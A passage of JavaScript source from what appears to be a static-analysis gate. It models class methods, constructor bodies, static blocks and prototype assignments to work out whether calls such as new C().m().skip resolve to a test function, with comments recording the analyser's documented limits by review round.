        if (!caseScalar) return null;
        if (caseScalar.kind === condScalar.kind &&
            String(caseScalar.value) ===
              String(condScalar.value)) {
          selected = i;
          break;
        }
      }
      if (selected === -1) selected = fallback;
      if (selected === -1) return { assigns: [] };
      const assigns = [];
      for (let i = selected; i < segments.length;
          i++) {
        const read = readAssignStatements(
          splitStatements(segments[i].text,
            segments[i].at),
          ctx, matches, (depth || 0) + 1);
        if (!read) return null;
        assigns.push(...read.assigns);
        if (read.break || read.done) {
          return { assigns, done: read.done,
            returnEntries: read.returnEntries };
        }
      }
      return { assigns };
    }
    // A labelled block/loop/if/try.
    const label = /^[A-Za-z_$][\w$]*\s*:\s*(?=[{])/
      .exec(trimmed) ||
      /^[A-Za-z_$][\w$]*\s*:\s*(?=(?:if|try|while|do|for|switch)(?![\w$]))/
        .exec(trimmed);
    if (label) {
      return readAssignStatement(
        { text: trimmed.slice(label[0].length),
          at: stmtAt + label[0].length },
        ctx, matches, (depth || 0) + 1);
    }
    const direct = readAssignExpr(
      { text: trimmed, at: stmtAt }, ctx, matches,
      depth);
    if (direct) return direct;
    // Expression wrappers: (assign), assign, 0,
    // literal ? assign : 0, literal && (assign),
    // void (assign).
    if (trimmed[0] === '(' && isWholeWrapped(trimmed)) {
      return readAssignStatement(
        { text: trimmed.slice(1, -1), at: stmtAt + 1 },
        ctx, matches, (depth || 0) + 1);
    }
    if (/^void(?![\w$])\s*/.test(trimmed)) {
      const voidHead = /^void(?![\w$])\s*/
        .exec(trimmed);
      return readAssignStatement(
        { text: trimmed.slice(voidHead[0].length),
          at: stmtAt + voidHead[0].length },
        ctx, matches, (depth || 0) + 1);
    }
    const commaParts = splitParts(trimmed, stmtAt);
    if (commaParts.length > 1) {
      const assigns = [];
      for (const part of commaParts) {
        if (isInertExpr(part)) continue;
        const read = readAssignStatement(part, ctx,
          matches, (depth || 0) + 1);
        if (!read || read.done || read.break) {
          return null;
        }
        assigns.push(...read.assigns);
      }
      return { assigns };
    }
    let bracketDepth = 0;
    for (let i = 0; i < trimmed.length; i++) {
      const c = trimmed[i];
      if (c === '(' || c === '[' || c === '{') {
        bracketDepth++;
      } else if (c === ')' || c === ']' ||
          c === '}') {
        bracketDepth--;
      } else if (c === '?' && bracketDepth === 0 &&
          trimmed[i + 1] !== '.' &&
          trimmed[i + 1] !== '?' &&
          trimmed[i - 1] !== '?') {
        let colon = -1;
        let colonDepth = 0;
        let nested = 0;
        for (let j = i + 1; j < trimmed.length; j++) {
          const d = trimmed[j];
          if (d === '(' || d === '[' || d === '{') {
            colonDepth++;
          } else if (d === ')' || d === ']' ||
              d === '}') {
            colonDepth--;
          } else if (colonDepth === 0 && d === '?') {
            nested++;
          } else if (colonDepth === 0 && d === ':') {
            if (nested === 0) {
              colon = j;
              break;
            }
            nested--;
          }
        }
        if (colon === -1) return null;
        const known = truthiness({
          text: trimmed.slice(0, i), at: stmtAt
        });
        if (!known) return null;
        const selected = known.truthy
          ? { text: trimmed.slice(i + 1, colon),
              at: stmtAt + i + 1 }
          : { text: trimmed.slice(colon + 1),
              at: stmtAt + colon + 1 };
        return readAssignStatement(selected, ctx,
          matches, (depth || 0) + 1);
      }
    }
    const logical = splitOps(trimmed, stmtAt);
    if (logical && logical.parts.length === 2) {
      const [left, right] = logical.parts;
      const op = logical.ops[0];
      const known = truthiness(left);
      if (known) {
        const selectsRight = op === '&&'
          ? known.truthy
          : op === '||' ? !known.truthy
          : known.nullish;
        if (selectsRight) {
          return readAssignStatement(right, ctx,
            matches, (depth || 0) + 1);
        }
        return { assigns: [] };
      }
      const leftRead = readAssignStatement(left, ctx,
        matches, (depth || 0) + 1);
      if (leftRead && isInertExpr(right)) {
        return leftRead;
      }
      return null;
    }
    if (isInertExpr(stmt)) return { assigns: [] };
    return null;
  };
  // Round-30 متوسط: a modelled constructor body —
  // this.m = () => test / this.m = test, an
  // Object.assign/defineProperty onto this, a
  // super(…) call with inert arguments, inert
  // statements, or a return of an object literal
  // (constructor(){ return {m: () => test}; }).
  // Round-31 متوسط: the same body through the one
  // statement reader above — logical/destructuring
  // assignment, literal control, and a return of a
  // built container or plain identity value.
  // Parameters (the documented unmodelled bound:
  // constructor(x) { this.m = () => test; } and a
  // body with an extra unmodelled statement stay
  // green), a computed this[key] assignment, a
  // return of anything else, or any other
  // statement leaves the constructor unmodelled:
  // which own member runs is then dataflow, as a
  // constructor was read whole before.
  const ctorBodiesReading = new Set();
  const parseConstructorBody = (bodyPart,
      paramsText, matches) => {
    const unmodelled = { modelled: false, assigns: [],
      returnEntries: null };
    if (paramsText.trim() !== '') return unmodelled;
    if (ctorBodiesReading.has(bodyPart.at)) {
      return unmodelled;
    }
    ctorBodiesReading.add(bodyPart.at);
    try {
      const read = readAssignStatements(
        splitStatements(bodyPart.text, bodyPart.at),
        { kind: 'ctor', className: null }, matches, 0);
      if (!read) return unmodelled;
      return { modelled: true, assigns: read.assigns,
        returnEntries: read.returnEntries || null };
    } finally {
      ctorBodiesReading.delete(bodyPart.at);
    }
  };
  // Round-28 متوسط: literal class method-shorthand
  // identity — class C{ m(){return test;} }
  // new C().m().skip and the static twin
  // class C{ static m(){return test;} } C.m().skip,
  // plus the class-expression spellings
  // new (class{ m(){return test;} })().m().skip /
  // (class{ static m(){return test;} }).m().skip.
  // The declaration form is non-local, so the call
  // site alone is rewritten to the value the method
  // returns (spelled over the call site and any
  // preceding punctuation/whitespace it needs, so
  // several call sites each unwrap and the
  // declaration and everything between stay where
  // the scans read them); a value too long for
  // that spelling falls back to keeping the return
  // span when only whitespace/semicolons sit
  // between declaration and call. Round-29 متوسط:
  // the same class reading takes a field holding
  // an arrow/function or a plain value (instance
  // and static), a quoted-name method, a private
  // method/field reached through a public wrapper
  // (this.#m()), literal class inheritance (the
  // superclass members merge under the subclass's,
  // as the contracts gate reads them), and a
  // top-level C.prototype.m = … / C.m = …
  // assignment before the use. A constructor, an
  // extends clause that is no literal/declared
  // class (instance form), a computed member, a
  // second binding or an unmodelled mutation of
  // the class name, or a call before the
  // declaration refuses: which method runs is then
  // dataflow, inside the documented bound, as is
  // an aliased class (const D = C; new D().m()).
  const parseClassAt = (at, matches) => {
    const head =
      /^class(?![\w$])\s*(?:([A-Za-z_$][\w$]*)\s*)?/
        .exec(text.slice(at, at + 128));
    if (!head) return null;
    let name = head[1] || null;
    let extendsExpr = false;
    let extendsAt = -1;
    const cursor = at + head[0].length;
    if (name === 'extends') {
      name = null;
      extendsExpr = true;
      extendsAt = cursor;
    } else if (/^extends(?![\w$])/
        .test(text.slice(cursor, cursor + 16))) {
      extendsExpr = true;
      extendsAt = cursor + 'extends'.length;
    }
    // A literal superclass (extends (class{…}) or
    // extends class{…}) is parsed whole first, so
    // its body brace is never read as this class's.
    let superLiteral = null;
    let bodyOpen = -1;
    if (extendsExpr) {
      let p = extendsAt;
      while (p < text.length && /\s/.test(text[p])) p++;
      let grouped = false;
      if (text[p] === '(') {
        grouped = true;
        p++;
        while (p < text.length && /\s/.test(text[p])) {
          p++;
        }
      }
      if (/^class(?![\w$])/.test(text.slice(p, p + 16))) {
        const superInfo = parseClassAt(p, matches);
        if (superInfo) {
          let q = superInfo.end;
          while (q < text.length && /\s/.test(text[q])) {
            q++;
          }
          if (grouped && text[q] === ')') {
            q++;
            while (q < text.length &&
                /\s/.test(text[q])) {
              q++;
            }
          }
          if (text[q] === '{') {
            bodyOpen = q;
            superLiteral = superInfo;
          }
        }
      }
    }
    let depth = 0;
    for (let i = cursor;
        bodyOpen === -1 &&
        i < Math.min(text.length, at + 4000); i++) {
      const c = text[i];
      if (c === '(' || c === '[') depth++;
      else if (c === ')' || c === ']') depth--;
      else if (c === '{' && depth === 0) {
        bodyOpen = i;
        break;
      } else if (c === ';' && depth === 0) break;
    }
    if (bodyOpen === -1) return null;
    const bodyClose = matches.get(bodyOpen);
    if (bodyClose === undefined ||
        bodyClose - at > 4000) {
      return null;
    }
    const body = text.slice(bodyOpen + 1, bodyClose);
    const base = bodyOpen + 1;
    const members = [];
    let hasConstructor = false;
    let hasComputed = false;
    let ctor = null;
    const staticBlockRanges = [];
    let i = 0;
    while (i < body.length) {
      while (i < body.length && /[\s;]/.test(body[i])) {
        i++;
      }
      if (i >= body.length) break;
      const start = i;
      let memberDepth = 0;
      let seenBrace = false;
      while (i < body.length) {
        const c = body[i];
        if (c === '{') {
          memberDepth++;
          seenBrace = true;
          i++;
        } else if (c === '}') {
          memberDepth--;
          i++;
          if (memberDepth === 0 && seenBrace) break;
        } else if (c === ';' && memberDepth === 0) {
          i++;
          break;
        } else {
          i++;
        }
      }
      const rawMember = body.slice(start, i);
      const memberText = rawMember.trim();
      if (memberText === '') continue;
      const memberAt = base + start +
        (rawMember.length -
          rawMember.trimStart().length);
      if (/^static\s*\{/.test(memberText)) {
        // Round-30 متوسط: a static block assigning
        // the identity — static { C.m = () => test; },
        // static { this.m = () => test; }, and the
        // prototype twin static { C.prototype.m =
        // () => test; } — read as the member it
        // defines, in member order beside the static
        // fields it interleaves with. Round-31
        // متوسط: the same block through the one
        // statement reader (logical/destructuring
        // assignment, literal control); a statement
        // it cannot read poisons the member target
        // it could carry, so an unknown-condition
        // override never leaves a stale identity
        // standing, while an unrelated statement
        // stays ignored as before.
        const braceAt = memberText.indexOf('{');
        staticBlockRanges.push({
          start: memberAt,
          end: memberAt + memberText.length
        });
        const inside = memberText.slice(braceAt + 1,
          memberText.lastIndexOf('}'));
        const insideAt = memberAt + braceAt + 1;
        const ctx = { kind: 'static', className: name };
        const statements = splitStatements(inside,
          insideAt);
        // Merge else/catch/finally orphans as the
        // statement reader does, per statement, so
        // one unknown statement poisons only itself.
        const merged = [];
        for (const statement of statements) {
          if (/^\s*(?:else|catch|finally)(?![\w$])/
              .test(statement.text) && merged.length) {
            const prev = merged[merged.length - 1];
            merged[merged.length - 1] = {
              text: prev.text + ';' + statement.text,
              at: prev.at
            };
          } else {
            merged.push(statement);
          }
        }
        for (const statement of merged) {
          const read = readAssignStatement(statement,
            ctx, matches, 0);
          if (read) {
            for (const assign of read.assigns) {
              const member = { key: assign.key,
                kind: 'staticAssign',
                isStatic: assign.isStatic,
                parsed: assign.parsed,
                valuePart: assign.valuePart };
              if (assign.logicalOp) {
                member.logicalOp = assign.logicalOp;
              }
              if (assign.unknownValue) {
                member.unknownValue = true;
              }
              members.push(member);
            }
            continue;
          }
          const ownerPat = name
            ? '(?:this|' +
              name.replace(/\$/g, '\\$') + ')'
            : 'this';
          const targetRe = new RegExp(
            '(?<![\\w$.])' + ownerPat +
            '\\s*(?:\\.\\s*prototype)?\\s*' +
            '(?:\\.\\s*(#?[A-Za-z_$][\\w$]*)' +
            '|\\[\\s*(?:\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\}\\s*)?\\])', 'g');
          let poisoned = false;
          for (const m of statement.text
              .matchAll(targetRe)) {
            let key = m[1];
            if (key === undefined) {
              const open = statement.text
                .indexOf('[', m.index);
              const close = statement.text
                .indexOf(']', open);
              const scalar = literalScalar({
                text: statement.text.slice(
                  open + 1, close),
                at: statement.at + open + 1
              });
              if (!scalar) continue;
              key = String(scalar.value);
            }
            members.push({ key,
              kind: 'staticAssign',
              isStatic: !/\.\\s*prototype/.test(m[0]),
              parsed: null, valuePart: null,
              unknownValue: true });
            poisoned = true;
          }
          if (!poisoned &&
              new RegExp('\\bObject\\s*(?:\\?\\.\\s*|\\.\\s*)' +
                '(?:assign|defineProperty|' +
                'defineProperties)\\s*\\(\\s*' +
                ownerPat +
                '(\\s*\\.\\s*prototype)?(?![\\w$])')
                .test(statement.text)) {
            const proto = new RegExp(
              '\\(\\s*' + ownerPat +
              '\\s*\\.\\s*prototype(?![\\w$])')
              .test(statement.text);
            members.push({ key: undefined,
              kind: 'staticAssign', isStatic: !proto,
              parsed: null, valuePart: null,
              unknownValue: true });
          }
        }
        continue;
      }
      let rest = memberText;
      let restAt = memberAt;
      let isStatic = false;
      const staticHead =
        /^static(?![\w$])\s+/.exec(rest);
      if (staticHead) {
        // static()/static = …/static; name the member
        // itself, unless a blanked quoted name stood
        // in the space (static 'm'(){…}).
        const after = rest.slice(staticHead[0].length);
        if (after !== '' &&
            !(/^[=(;]/.test(after) &&
              quotedKeyBefore(
                restAt + staticHead[0].length) ===
                undefined)) {
          isStatic = true;
          rest = after;
          restAt += staticHead[0].length;
        }
      }
      const method = parseMethodShorthand(
        rest, restAt, base + start);
      if (method) {
        if (method.key === undefined) {
          hasComputed = true;
        }
        if (!isStatic &&
            method.key === 'constructor' &&
            method.kind === 'method') {
          hasConstructor = true;
          const openIdx = rest.indexOf('(');
          const closeParen = openIdx === -1
            ? undefined
            : matches.get(restAt + openIdx);
          let brace = closeParen === undefined
            ? -1 : closeParen + 1;
          while (brace >= 0 && brace < text.length &&
              /\s/.test(text[brace])) {
            brace++;
          }
          const bodyClose = brace >= 0 &&
              text[brace] === '{'
            ? matches.get(brace) : undefined;
          ctor = bodyClose === undefined || ctor
            ? { modelled: false, assigns: [],
                returnEntries: null }
            : parseConstructorBody({
                text: text.slice(brace + 1, bodyClose),
                at: brace + 1
              }, text.slice(restAt + openIdx + 1,
                closeParen), matches);
        }
        members.push({ key: method.key,
          kind: method.kind, isStatic,
          parsed: method.parsed,
          paramIdentity: method.paramIdentity,
          valuePart: null });
        continue;
      }
      // A field (or a private member): its key may
      // override a method of the same name, and its
      // initializer is the identity the member
      // access/call evaluates to — an arrow/function
      // (m = () => test, static m = function(){…},
      // #m = () => test, 'm' = () => test) through
      // the one identity reader, a plain value
      // (m = test) as itself.
      let eq = -1;
      let fieldDepth = 0;
      for (let j = 0; j < rest.length; j++) {
        const c = rest[j];
        if (c === '(' || c === '[' || c === '{') {
          fieldDepth++;
        } else if (c === ')' || c === ']' ||
            c === '}') {
          fieldDepth--;
        } else if (c === '=' && fieldDepth === 0 &&
            rest[j + 1] !== '>' &&
            rest[j + 1] !== '=' &&
            (j === 0 ||
             !'=!<>+-*/%&|^'.includes(rest[j - 1]))) {
          eq = j;
          break;
        }
      }
      const keyText = (eq === -1 ? rest
        : rest.slice(0, eq)).trim().replace(/;$/, '');
      let key;
      const privateName =
        /^#([A-Za-z_$][\w$]*)$/.exec(keyText);
      const fieldName =
        /^[A-Za-z_$][\w$]*$/.exec(keyText);
      const numericName = /^\d+(?:\.\d+)?$/
        .exec(keyText);
      if (privateName) {
        key = '#' + privateName[1];
      } else if (fieldName) {
        key = fieldName[0];
      } else if (numericName) {
        key = String(Number(numericName[0]));
      } else if (keyText.startsWith('[') &&
          keyText.endsWith(']')) {
        const scalar = literalScalar({
          text: keyText.slice(1, -1),
          at: restAt + rest.indexOf('[') + 1 });
        if (scalar) {
          key = scalar.kind === 'bigint'
            ? String(BigInt(scalar.value))
            : String(scalar.value);
        } else {
          hasComputed = true;
        }
      } else if (keyText === '') {
        // A quoted name blanked to space: read it
        // back before the '=' (or the member end).
        key = quotedKeyBefore(eq === -1
          ? restAt + rest.length : restAt + eq);
        if (key === undefined) hasComputed = true;
      } else {
        hasComputed = true;
      }
      let valuePart = null;
      let parsed = null;
      if (eq !== -1) {
        let valueText = rest.slice(eq + 1);
        const semi = /;\s*$/.exec(valueText);
        if (semi) {
          valueText = valueText.slice(0, semi.index);
        }
        valuePart = { text: valueText,
          at: restAt + eq + 1 };
        parsed = functionValueIdentity(valuePart);
      }
      members.push({ key, kind: 'field', isStatic,
        parsed, valuePart });
    }
    const info = { name, extendsExpr, bodyOpen,
      bodyClose, end: bodyClose + 1, members,
      hasConstructor, hasComputed, declAt: at,
      superLiteral, ctor, isFunction: false,
      staticBlockRanges,
      extendsPart: extendsExpr
        ? { text: text.slice(extendsAt, bodyOpen),
            at: extendsAt }
        : null };
    for (const member of members) member.owner = info;
    return info;
  };
  let classDeclCacheText = null;
  let classDeclCache = null;
  const classDeclarations = () => {
    if (classDeclCacheText === text) {
      return classDeclCache;
    }
    const map = new Map();
    for (const m of text.matchAll(
        /\bclass\s+([A-Za-z_$][\w$]*)/g)) {
      const prev = prevInfo(m.index);
      const isDecl = prev.char === '' ||
        ';{}'.includes(prev.char) ||
        prev.word === 'export' ||
        prev.word === 'default';
      if (!isDecl) continue;
      const info = parseClassAt(m.index, getMatches());
      if (!info || info.name !== m[1]) continue;
      if (!map.has(m[1])) map.set(m[1], []);
      map.get(m[1]).push(info);
    }
    // Round-30 متوسط: a function-constructor
    // declaration read as the class it constructs —
    // function C(){} C.prototype.m = function()
    // {return test;}; new C().m(), function C()
    // { this.m = () => test; }, and the
    // C.prototype = {m(){return test;}} replacement
    // in classAssignments below. Only a declaration
    // some use could select through (a member, a
    // construction, an extends) is registered, so
    // an ordinary helper function is never read as
    // a constructor it is not used as.
    for (const m of text.matchAll(
        /\bfunction\s+([A-Za-z_$][\w$]*)\s*\(/g)) {
      const prev = prevInfo(m.index);
      const isDecl = prev.char === '' ||
        ';{}'.includes(prev.char) ||
        prev.word === 'export' ||
        prev.word === 'default';
      if (!isDecl || prev.word === 'async') continue;
      const name = m[1];
      const esc = name.replace(/\$/g, '\\$');
      if (!new RegExp('(?<![\\w$.])' + esc +
          '\\s*(?:\\.|\\[)|\\bnew\\s+' + esc +
          '\\b|\\bextends\\s*\\(?\\s*' + esc +
          '\\b').test(text)) {
        continue;
      }
      const matches = getMatches();
      const open = m.index + m[0].length - 1;
      const close = matches.get(open);
      if (close === undefined) continue;
      let brace = close + 1;
      while (brace < text.length &&
          /\s/.test(text[brace])) {
        brace++;
      }
      if (text[brace] !== '{') continue;
      const bodyClose = matches.get(brace);
      if (bodyClose === undefined) continue;
      const ctor = bodyClose - m.index > 4000
        ? { modelled: false, assigns: [],
            returnEntries: null }
        : parseConstructorBody({
            text: text.slice(brace + 1, bodyClose),
            at: brace + 1
          }, text.slice(open + 1, close), matches);
      const info = { name, extendsExpr: false,
        bodyOpen: brace, bodyClose,
        end: bodyClose + 1, members: [],
        hasConstructor: true, hasComputed: false,
        declAt: m.index, superLiteral: null,
        extendsPart: null, ctor, isFunction: true };
      if (!map.has(name)) map.set(name, []);
      map.get(name).push(info);
    }
    classDeclCacheText = text;
    classDeclCache = map;
    return map;
  };
  // Round-29 متوسط: top-level assignments onto a
  // declared class — C.prototype.m = function(){…};
  // and its static twin C.m = () => …; — read as
  // members of the class, in statement order. Only
  // a definite-key assignment at top level (brace
  // depth zero, statement position, semicolon
  // terminated) before the use is modelled; a
  // conditional/computed/nested assignment to a
  // key that could be the selected one refuses in
  // classDeclUseOk below, as does any other
  // prototype read/mutation before the use.
  let classAssignCacheText = null;
  let classAssignCache = null;
  const classAssignments = (name, matches) => {
    if (classAssignCacheText !== text) {
      classAssignCacheText = text;
      classAssignCache = new Map();
    }
    if (classAssignCache.has(name)) {
      return classAssignCache.get(name);
    }
    const assignments = [];
    classAssignCache.set(name, assignments);
    let braceDepth = null;
    const depthAt = (pos) => {
      if (!braceDepth) {
        braceDepth = new Int32Array(text.length + 1);
        for (let i = 0; i < text.length; i++) {
          braceDepth[i + 1] = braceDepth[i] +
            (text[i] === '{' ? 1
              : text[i] === '}' ? -1 : 0);
        }
      }
      return braceDepth[pos];
    };
    const nameRe = new RegExp(
      '(?<![\\w$.])' + name + '(?![\\w$])', 'g');
    for (const m of text.matchAll(nameRe)) {
      let pos = m.index + name.length;
      const segments = [];
      for (;;) {
        const member = memberNameAfter(pos, matches);
        if (member) {
          segments.push(member);
          pos = member.end;
          continue;
        }
        const bracket = /^\s*(?:\?\.)?\s*\[/
          .exec(text.slice(pos, pos + 16));
        if (!bracket) break;
        const open = pos + bracket[0].length - 1;
        const close = matches.get(open);
        if (close === undefined) break;
        segments.push({ name: undefined,
          end: close + 1 });
        pos = close + 1;
      }
      if (segments.length === 0 ||
          segments.length > 2) {
        continue;
      }
      let eq = pos;
      while (eq < text.length && /\s/.test(text[eq])) {
        eq++;
      }
      const logicalOp = ['??=', '||=', '&&=']
        .find((op) => text.startsWith(op, eq));
      if (!logicalOp &&
          (text[eq] !== '=' || text[eq + 1] === '=' ||
           text[eq + 1] === '>')) {
        continue;
      }
      const valueStart = eq + (logicalOp ? 3 : 1);
      let depth = 0;
      let end = -1;
      for (let i = valueStart; i < text.length; i++) {
        const c = text[i];
        if (c === '(' || c === '[' || c === '{') {
          depth++;
        } else if (c === ')' || c === ']' ||
            c === '}') {
          if (depth === 0) break;
          depth--;
        } else if (depth === 0 && c === ';') {
          end = i + 1;
          break;
        } else if (depth === 0 && c === ',') {
          break;
        }
      }
      const complete = end !== -1;
      if (!complete) end = valueStart;
      const prev = prevInfo(m.index);
      const topLevel = complete &&
        depthAt(m.index) === 0 &&
        (prev.char === '' || ';{}'.includes(prev.char));
      const valuePart = {
        text: text.slice(valueStart,
          complete ? end - 1 : valueStart),
        at: valueStart
      };
      const isPrototype = segments.length === 2 &&
        segments[0].name === 'prototype';
      const assignment = {
        start: m.index, protoAt: m.index,
        targetAt: m.index, end,
        topLevel, complete,
        isStatic: !isPrototype,
        key: isPrototype
          ? segments[1].name
          : segments.length === 1
            ? segments[0].name : undefined,
        segments: segments.map((s) => s.name),
        valuePart,
        parsed: complete
          ? functionValueIdentity(valuePart) : null
      };
      if (logicalOp) assignment.logicalOp = logicalOp;
      if (segments.length === 1 &&
          segments[0].name === 'prototype') {
        // Round-30 متوسط: C.prototype = {m()
        // {return test;}} replaces the prototype
        // whole; a non-literal replacement could
        // carry any key and refuses at the use.
        assignment.isStatic = false;
        const container = complete &&
          literalContainer(valuePart);
        if (container && container.kind === 'object') {
          assignment.protoReplace = true;
          assignment.entries = container.entries;
        } else {
          assignment.protoReplaceUnknown = true;
        }
      }
      assignments.push(assignment);
    }
    // Round-30 متوسط: Object.assign(C.prototype,
    // {m(){return test;}}), defineProperty/
    // defineProperties on C.prototype (and the
    // static twins on C itself) as the assignments
    // they are, in statement order. A non-literal
    // source/descriptor/key records an unknown
    // assignment, which refuses at the use.
    const escName = name.replace(/\$/g, '\\$');
    for (const m of text.matchAll(
        /\bObject\s*(?:\?\.\s*|\.\s*)(assign|defineProperty|defineProperties)\s*(?:\?\.\s*)?\(/g)) {
      const open = m.index + m[0].length - 1;
      const call = callArgsAfter(open, matches);
      if (!call || call.args.length === 0) continue;
      const target = new RegExp(
        '^(\\s*)' + escName +
        '(\\s*(?:\\?\\.\\s*|\\.\\s*)prototype)?\\s*$')
        .exec(call.args[0].text);
      if (!target) continue;
      const isStatic = !target[2];
      const protoAt = call.args[0].at +
        target[1].length;
      let end = call.end;
      while (end < text.length &&
          /\s/.test(text[end])) {
        end++;
      }
      const complete = text[end] === ';';
      if (complete) end++;
      const prev = prevInfo(m.index);
      const topLevel = complete &&
        depthAt(m.index) === 0 &&
        (prev.char === '' || ';{}'.includes(prev.char));
      const pushAssignment = (entry) => {
        assignments.push({
          start: m.index, protoAt, end, topLevel,
          complete, isStatic,
          key: entry ? entry.key : undefined,
          segments: isStatic
            ? [entry ? entry.key : undefined]
            : ['prototype',
               entry ? entry.key : undefined],
          valuePart: entry ? entry.value : null,
          parsed: entry ? entry.methodIdentity : null,
          mutation: true
        });
      };
      if (m[1] === 'assign') {
        if (call.args.length < 2) {
          pushAssignment(null);
          continue;
        }
        for (const sourceArg of call.args.slice(1)) {
          const scalar = literalScalar(sourceArg);
          if (scalar && scalar.kind !== 'string') {
            continue;
          }
          const source = literalContainer(sourceArg);
          if (!source || source.kind !== 'object') {
            pushAssignment(null);
            continue;
          }
          for (const entry of source.entries) {
            if (entry.protoCandidate) continue;
            pushAssignment(entry.unknown ? null : entry);
          }
        }
      } else if (m[1] === 'defineProperty') {
        const keyScalar = call.args[1] &&
          literalScalar(call.args[1]);
        const defined = keyScalar && call.args[2] &&
          descriptorEntry(
            keyScalar.kind === 'bigint'
              ? String(BigInt(keyScalar.value))
              : String(keyScalar.value),
            call.args[2]);
        pushAssignment(defined || null);
      } else {
        const defined = call.args[1] &&
          descriptorEntries(call.args[1]);
        if (!defined) {
          pushAssignment(null);
        } else {
          for (const entry of defined) {
            pushAssignment(entry);
          }
        }
      }
    }
    // Round-31 متوسط: the top-level sisters of the
    // static-block forms — C.m ??= () => test,
    // [C.m] = [() => test], if (true) C.m = …,
    // try { C.prototype.m = … } catch {} — read by
    // the same statement reader over top-level
    // statements segmented at depth zero. A nested
    // destructuring target the reader cannot model
    // records an unknown assignment, which refuses
    // at the use (a modelled static-block target
    // is exempted there by its range).
    const topStatements = [];
    {
      let start = 0;
      let bracketDepth = 0;
      for (let i = 0; i < text.length; i++) {
        const c = text[i];
        if (c === '(' || c === '[' || c === '{') {
          bracketDepth++;
        } else if (c === ')' || c === ']' ||
            c === '}') {
          bracketDepth--;
          if (bracketDepth === 0 && c === '}') {
            const rest = text.slice(i + 1);
            if (!/^\s*(?:else|catch|finally|while)(?![\w$])/
                .test(rest) &&
                !/^\s*(?:\?\.\s*|\.\s*[A-Za-z_$]|=>|&&|\|\||\?\?|[+\-*/%&|^<>=!?:,])/
                  .test(rest)) {
              topStatements.push({
                text: text.slice(start, i + 1),
                at: start, end: i + 1
              });
              start = i + 1;
            }
          }
        } else if (c === ';' && bracketDepth === 0) {
          topStatements.push({
            text: text.slice(start, i), at: start,
            end: i + 1
          });
          start = i + 1;
        }
      }
      if (start < text.length) {
        topStatements.push({
          text: text.slice(start), at: start,
          end: text.length
        });
      }
    }
    const targetOccurrence = new RegExp(
      '(?<![\\w$.])' + escName +
      '\\s*(?:\\.\\s*prototype\\s*)?' +
      '(?:\\.\\s*[A-Za-z_$][\\w$]*|\\[)');
    for (const statement of topStatements) {
      const trimmed = statement.text.trim();
      if (trimmed === '' ||
          /^(?:class|function|const|let|var|import|export)(?![\w$])/
            .test(trimmed) ||
          !targetOccurrence.test(statement.text)) {
        continue;
      }
      const lead = statement.text.length -
        statement.text.trimStart().length;
      const read = readAssignStatement(
        { text: trimmed, at: statement.at + lead },
        { kind: 'top', className: name }, matches, 0);
      if (!read) continue;
      for (const assign of read.assigns) {
        const duplicate = assignments.find(
          (existing) =>
            existing.targetAt === assign.targetAt &&
            existing.key === assign.key &&
            existing.isStatic === assign.isStatic);
        if (duplicate) {
          // The direct scan saw the assignment inside
          // its literal control; the statement reader
          // models the whole top-level statement, so
          // the assignment is modelled after all.
          if (!duplicate.topLevel) {
            duplicate.start = statement.at + lead;
            duplicate.end = statement.end;
            duplicate.topLevel = true;
            duplicate.complete = true;
          }
          continue;
        }
        const recorded = {
          start: statement.at + lead,
          protoAt: assign.targetAt,
          targetAt: assign.targetAt,
          end: statement.end,
          topLevel: true, complete: true,
          isStatic: assign.isStatic,
          key: assign.key,
          segments: assign.isStatic
            ? [assign.key]
            : ['prototype', assign.key],
          valuePart: assign.valuePart,
          parsed: assign.parsed
        };
        if (assign.logicalOp) {
          recorded.logicalOp = assign.logicalOp;
        }
        if (assign.unknownValue) {
          recorded.unknownValue = true;
        }
        assignments.push(recorded);
      }
    }
    const destrTargetRe = new RegExp(
      '(?<![\\w$.])' + escName +
      '\\s*(\\.\\s*prototype\\s*)?' +
      '(?:\\.\\s*([A-Za-z_$][\\w$]*)|\\[\\s*(?:\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\}\\s*)?\\])',
      'g');
    for (const m of text.matchAll(destrTargetRe)) {
      let before = m.index - 1;
      while (before >= 0 && /\s/.test(text[before])) {
        before--;
      }
      let after = m.index + m[0].length;
      while (after < text.length &&
          /\s/.test(text[after])) {
        after++;
      }
      if (!'[:,{'.includes(text[before] || '') ||
          !'],}='.includes(text[after] || '')) {
        continue;
      }
      if (assignments.some((assignment) =>
          m.index >= assignment.start &&
          m.index < assignment.end)) {
        continue;
      }
      let key = m[2];
      if (key === undefined) {
        const open = text.indexOf('[', m.index);
        const close = text.indexOf(']', open);
        const scalar = literalScalar({
          text: text.slice(open + 1, close),
          at: open + 1
        });
        if (!scalar) continue;
        key = String(scalar.value);
      }
      assignments.push({
        start: m.index, protoAt: m.index,
        targetAt: m.index, end: m.index + m[0].length,
        topLevel: false, complete: false,
        isStatic: !m[1], key,
        segments: m[1] ? ['prototype', key] : [key],
        valuePart: null, parsed: null,
        unknownValue: true
      });
    }
    assignments.sort((a, b) => a.start - b.start);
    return assignments;
  };
  const classDeclUseOk = (info, methodName, at,
      isStatic, matches) => {
    const name = info.name;
    if (at < info.end ||
        classDeclarations().get(name).length !== 1) {
      return false;
    }
    const refusals = [
      new RegExp('\\b(?:const|let|var)\\s+' +
        name + '\\b'),
      new RegExp('\\b(?:const|let|var)\\s*[{[][^}\\]]*\\b' +
        name + '\\b'),
      new RegExp('(?<![\\w$.])' + name +
        '\\s*(?:=(?![=>])|\\+\\+|--|[-+*/%&|^]=)'),
      new RegExp('(?:\\+\\+|--)\\s*' + name + '\\b'),
      new RegExp('\\bdelete\\s+(?:\\(\\s*)?' + name +
        '\\b'),
      // A compound/update assignment onto a member
      // is a mutation this reading does not model.
      // A logical assignment is modelled (round-31)
      // and checked separately below, so a nested
      // one still refuses while a static-block or
      // top-level one reads as the member it sets.
      new RegExp('(?<![\\w$.])' + name +
        '\\s*(?:\\.\\s*[A-Za-z_$][\\w$]*|\\[[^\\]]*\\])' +
        '\\s*(?:\\+\\+|--|[-+*/%&|^]=|<<=|>>=|>>>=|' +
        '\\*\\*=)'),
      // defineProperty/assign onto the class or
      // its prototype are modelled assignments
      // below; Reflect.set / setPrototypeOf onto
      // it are not.
      new RegExp('\\b(?:set|setPrototypeOf)' +
        '\\s*\\(\\s*' + name + '\\b'),
      new RegExp('(?<![\\w$.])' + name + '\\s*=>'),
      new RegExp('\\bcatch\\s*\\(\\s*' + name + '\\b'),
      new RegExp('\\bimport\\b[^;]*\\b' + name + '\\b')
    ];
    if (refusals.some((re) => re.test(text))) {
      return false;
    }
    const assignments = classAssignments(name, matches);
